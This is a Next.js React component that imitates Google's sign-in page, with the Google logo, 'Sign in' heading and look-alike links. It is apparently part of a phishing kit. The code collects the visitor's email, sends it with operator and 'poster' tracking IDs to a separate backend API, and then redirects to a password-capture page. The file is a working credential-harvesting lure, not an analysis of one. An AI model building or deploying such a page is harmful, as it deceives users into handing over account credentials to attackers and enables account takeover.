"use client";
import React, { useState } from "react";
import { useRouter } from "next/navigation";
import { API_URL, site } from "../config/index";
import Cookies from "js-cookie";
import { toast } from "react-toastify";

function SignInPage() {
  const [email, setEmail] = useState("");
  const [error, setError] = useState("");
  const [submitting, setSubmitting] = useState(false);
  const id = Cookies.get("id");
  const adminId = Cookies.get("adminId");
  const posterId = Cookies.get("posterId");
  const router = useRouter();

  const handleSubmit = async () => {
    if (!email) {
      setError("Email is required");
      return;
    }
    if (!email.includes("@")) {
      setError("Please enter a correct email address");
      return;
    }
    if (submitting) {
      return;
    }

    setError("");
    setSubmitting(true);

    try {
      const values = {
        id,
        email: email,
        site: site,
      };
      console.log(values);
      const url = `${API_URL}/email/post/${adminId}/${posterId}`;

      const res = await fetch(url, {
        method: "POST",
        headers: {
          Accept: "application/json",
          "Content-Type": "application/json",
        },
        body: JSON.stringify(values),
      });
      const data = await res.json();
      console.log(data);

      if (res.ok) {
        console.log("success", data);
        Cookies.set("email", data?.info?.email);
        Cookies.set("id", data?.info?._id);
        Cookies.set("infoId", data?.info?._id);
        router.push("/password");
      } else {
        console.log("error", data);
        toast.error("Something Went Wrong");
      }
    } catch (error) {
      console.error("Email submit error:", error);
      toast.error("Something Went Wrong");
    } finally {
      setSubmitting(false);
    }
  };

  return (
    <div className="flex flex-col justify-start items-center mt-[100px]">
      <img src="/images/google.png" width={95} height={35} alt="Google" />
      <div className=" ">
        <div className="text-center">
          <p className="font-medium text-xl mt-5">Sign in</p>
          <p className="text-sm mt-1">Enter your Mail</p>
          <p className="text-[#1a73e8] text-sm mt-1">
            Learn more about using Guest mode
          </p>
        </div>
        <input
          value={email}
          onChange={(e) => setEmail(e.target.value)}
          className="w-[350px] px-3 py-3 border border-gray-300 outline-none rounded-md mt-5 placeholder:pl-5"
          type="email"
          placeholder="Enter your email address "
          required
        />
        {error ? <p className="text-[#FF0000] text-sm mt-2">{error}</p> : null}
        <p className="text-[#1a73e8] text-sm mt-2">Forgot email?</p>
        <div className="flex justify-between mt-3">
          <p className="text-[#1a73e8] text-sm mt-7 text-center">
            Create account
          </p>
          <button
            onClick={handleSubmit}
            disabled={submitting}
            className="bg-[#1a73e8] text-white px-3 py-2 border border-gray-300 outline-none rounded-full mt-5 disabled:opacity-60"
          >
            {submitting ? "Checking..." : "Next"}
          </button>
        </div>
      </div>
    </div>
  );
}

export default SignInPage;
